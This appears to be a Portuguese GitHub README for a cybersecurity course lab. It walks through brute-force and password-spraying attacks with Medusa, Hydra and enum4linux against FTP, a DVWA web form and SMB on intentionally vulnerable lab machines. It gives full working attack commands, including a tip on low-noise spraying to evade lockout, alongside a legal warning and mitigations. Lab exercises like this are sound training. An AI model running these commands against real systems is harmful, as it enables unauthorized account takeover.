# 🔐 Ataques de Força Bruta com Kali Linux e Medusa

Projeto prático de auditoria de segurança em ambiente controlado, simulando ataques de **força bruta** e **password spraying** contra serviços vulneráveis (FTP, formulário web e SMB), com foco em **entendimento das técnicas** e **medidas de mitigação**.

> Desafio de projeto — trilha de Cybersecurity. Todo o conteúdo foi executado em laboratório isolado, com máquinas intencionalmente vulneráveis.

---

## ⚠️ Aviso Ético e Legal

Este material tem finalidade **exclusivamente educacional**. Todos os testes foram realizados em um **laboratório próprio e isolado** (rede host-only, sem acesso à internet), usando máquinas criadas para serem vulneráveis (Metasploitable 2 e DVWA).

**Executar estas técnicas contra sistemas de terceiros sem autorização formal por escrito é crime** (no Brasil, Lei nº 12.737/2012 — "Lei Carolina Dieckmann" — e Marco Civil da Internet). Pentest real só acontece com contrato e escopo definidos.

---

## 🎯 Objetivos de Aprendizagem

- Compreender ataques de força bruta em diferentes serviços (FTP, Web, SMB);
- Utilizar Kali Linux e Medusa para auditoria em ambiente controlado;
- Documentar o processo técnico de forma clara e reproduzível;
- Reconhecer vulnerabilidades comuns e propor mitigação;
- Usar o GitHub como portfólio técnico.

---

## 🧪 Ambiente do Laboratório

| Item | Descrição |
|------|-----------|
| **Virtualizador** | Oracle VirtualBox |
| **Atacante** | Kali Linux |
| **Alvo** | Metasploitable 2 (FTP, SMB) + DVWA (web) |
| **Rede** | Interna / Host-Only (sem saída para internet) |

### Topologia

```
┌─────────────────┐         Rede Host-Only          ┌──────────────────────┐
│   Kali Linux    │   192.168.56.0/24 (isolada)     │   Metasploitable 2    │
│  (atacante)     │ ──────────────────────────────> │   + DVWA              │
│ 192.168.56.101  │                                  │   192.168.56.102      │
└─────────────────┘                                  └──────────────────────┘
```

### Configuração da rede no VirtualBox

1. Em cada VM: **Configurações → Rede → Adaptador 1 → Conectado a: Rede Host-Only** (ex.: `vboxnet0`).
2. No Kali, confirme o IP e o alcance do alvo:

```bash
ip a                     # descobre o IP do Kali
ping -c 3 192.168.56.102 # confirma conectividade com o alvo
```

3. Descoberta de serviços no alvo com Nmap:

```bash
nmap -sV -p 21,139,445,80 192.168.56.102
```

Saída esperada (resumida):

```
21/tcp   open  ftp         vsftpd 2.3.4
80/tcp   open  http        Apache httpd 2.2.8   (DVWA)
139/tcp  open  netbios-ssn Samba smbd 3.X
445/tcp  open  netbios-ssn Samba smbd 3.X
```

---

## 🛠️ Sobre o Medusa

Medusa é um brute-forcer de login **paralelo, modular e por rede**. Sintaxe base:

```bash
medusa -h <alvo> -u <usuário> -P <wordlist_senhas> -M <módulo> [opções]
```

| Flag | Função |
|------|--------|
| `-h` | Host alvo (`-H` para lista de hosts) |
| `-u` | Usuário único (`-U` para lista de usuários) |
| `-p` | Senha única (`-P` para lista de senhas) |
| `-M` | Módulo do serviço (`ftp`, `smbnt`, `web-form`, `ssh`...) |
| `-t` | Threads paralelas |
| `-f` | Para no primeiro login válido encontrado (por host) |
| `-n` | Porta customizada |

Listar módulos disponíveis:

```bash
medusa -d
```

---

## 🚩 Cenário 1 — Força Bruta em FTP (Metasploitable 2)

O FTP do Metasploitable (vsftpd) aceita credenciais fracas. Objetivo: descobrir uma senha válida testando combinações.

### Comando

```bash
medusa -h 192.168.56.102 -u msfadmin -P wordlists/pass.txt -M ftp -t 4 -f
```

Testando **vários usuários** de uma lista:

```bash
medusa -h 192.168.56.102 -U wordlists/users.txt -P wordlists/pass.txt -M ftp -t 4
```

### Resultado esperado

```
ACCOUNT FOUND: [ftp] Host: 192.168.56.102 User: msfadmin Password: msfadmin [SUCCESS]
```

### Validação do acesso

```bash
ftp 192.168.56.102
# Name: msfadmin
# Password: msfadmin
# ftp> ls   → confirma login e listagem de arquivos
```

---

## 🚩 Cenário 2 — Força Bruta em Formulário Web (DVWA)

Alvo: página **Brute Force** do DVWA (`DVWA Security = Low`). O login é enviado via **GET** e, em caso de erro, a resposta contém a string `Username and/or password incorrect`.

### Pré-requisito: capturar os cookies de sessão

A página exige sessão autenticada no DVWA. Faça login no navegador (`admin` / `password`), abra as DevTools (F12 → Application/Storage → Cookies) e copie:

- `PHPSESSID=<valor>`
- `security=low`

### Comando (módulo `web-form` do Medusa)

```bash
medusa -h 192.168.56.102 -U wordlists/users.txt -P wordlists/pass.txt \
  -M web-form -t 2 \
  -m FORM:"/dvwa/vulnerabilities/brute/index.php" \
  -m FORM-DATA:"GET?username=&password=&Login=Login" \
  -m DENY-SIGNAL:"Username and/or password incorrect" \
  -m "HEADER:Cookie: PHPSESSID=COLE_AQUI; security=low"
```

- `DENY-SIGNAL` → string que indica **falha** no login (o Medusa deduz sucesso por ausência dela).
- `FORM-DATA:"GET?..."` → método e campos do formulário.

### Alternativa com Hydra (muito usada para este cenário)

```bash
hydra 192.168.56.102 http-get-form \
  "/dvwa/vulnerabilities/brute/index.php:username=^USER^&password=^PASS^&Login=Login:Username and/or password incorrect:H=Cookie: PHPSESSID=COLE_AQUI; security=low" \
  -L wordlists/users.txt -P wordlists/pass.txt
```

### Resultado esperado

```
[80][http-get-form] host: 192.168.56.102  login: admin  password: password
```

> 💡 Repita com `DVWA Security = High` e observe como o **token anti-CSRF** e o **rate limiting** quebram o ataque automatizado — essa comparação é o coração do aprendizado.

---

## 🚩 Cenário 3 — Password Spraying em SMB + Enumeração de Usuários

**Força bruta** = muitas senhas contra 1 usuário.
**Password spraying** = **1 senha comum** contra **muitos usuários** — evita bloqueio de conta por excesso de tentativas.

### Passo 1 — Enumerar usuários (enum4linux)

```bash
enum4linux -U 192.168.56.102
```

Extrai usuários do compartilhamento Samba (ex.: `msfadmin`, `user`, `service`, `postgres`). Salve-os em `wordlists/users.txt`.

### Passo 2 — Spraying com Medusa (módulo `smbnt`)

```bash
medusa -h 192.168.56.102 -U wordlists/users.txt -p "msfadmin" -M smbnt -t 1
```

- `-p "msfadmin"` → **uma única senha** testada em **todos** os usuários.
- `-t 1` → baixa concorrência, mais discreto (menos ruído / menos chance de bloqueio).

### Resultado esperado

```
ACCOUNT FOUND: [smbnt] Host: 192.168.56.102 User: msfadmin Password: msfadmin [SUCCESS]
```

### Validação do acesso

```bash
smbclient -L //192.168.56.102 -U msfadmin
smbclient //192.168.56.102/tmp -U msfadmin
```

---

## 📋 Wordlists

Wordlists simples usadas no laboratório estão em [`/wordlists`](./wordlists):

- [`users.txt`](./wordlists/users.txt) — usuários comuns / enumerados
- [`pass.txt`](./wordlists/pass.txt) — senhas fracas comuns

No Kali também existem listas prontas, como a clássica:

```bash
/usr/share/wordlists/rockyou.txt   # (descompacte: gunzip rockyou.txt.gz)
```

---

## 🛡️ Recomendações de Mitigação

| Vetor | Mitigação |
|-------|-----------|
| **Senhas fracas** | Política de senhas fortes (tamanho ≥ 12, complexidade) e proibição de senhas vazadas (checar contra listas conhecidas). |
| **Tentativas ilimitadas** | **Lockout** por nº de tentativas + **rate limiting** / throttling por IP. |
| **Força bruta em login** | **MFA / 2FA** — mesmo com a senha certa, o acesso exige segundo fator. |
| **Formulários web** | **Token anti-CSRF**, CAPTCHA após N erros, atraso progressivo na resposta. |
| **FTP/SMB legados** | Desativar protocolos obsoletos (vsftpd 2.3.4, SMBv1); usar SFTP/FTPS; segmentar a rede. |
| **Password spraying** | Monitorar **1 senha em muitas contas** (padrão típico); alertas de autenticação anômala. |
| **Detecção** | Logs centralizados (SIEM), alertas de múltiplas falhas de login, fail2ban. |
| **Superfície de ataque** | Fechar portas/serviços não usados; princípio do menor privilégio. |

### Exemplo prático: `fail2ban` para FTP

```bash
sudo apt install fail2ban
# /etc/fail2ban/jail.local
# [vsftpd]
# enabled = true
# maxretry = 3
# bantime = 3600
```

---

## 🧠 Aprendizados / Reflexões

- Força bruta depende de **duas fraquezas combinadas**: senhas previsíveis **e** ausência de limite de tentativas. Resolver qualquer uma já reduz drasticamente o risco.
- **Password spraying** é mais perigoso na prática do que a força bruta "barulhenta": por usar uma senha por conta, ele **passa despercebido** de defesas baseadas só em lockout.
- A diferença entre DVWA `Low` e `High` mostra, na prática, o valor de **token anti-CSRF** e **rate limiting**.
- Enumeração (SMB/enum4linux) antecede o ataque: **conhecer os usuários** torna o spraying viável. Por isso **ocultar nomes de usuário** também é defesa.

---

## 📁 Estrutura do Repositório

```
desafio-medusa-bruteforce/
├── README.md
├── wordlists/
│   ├── users.txt
│   └── pass.txt
├── scripts/
│   ├── ftp_bruteforce.sh
│   ├── dvwa_bruteforce.sh
│   └── smb_spray.sh
└── images/          # (opcional) capturas de tela das execuções
```

---

## 📚 Referências

- Medusa — `man medusa` / `medusa -d`
- OWASP — *Blocking Brute Force Attacks*
- Metasploitable 2 — Rapid7 (documentação do alvo)
- DVWA — Damn Vulnerable Web Application
- Kali Linux Tools — Nmap, Hydra, enum4linux, smbclient
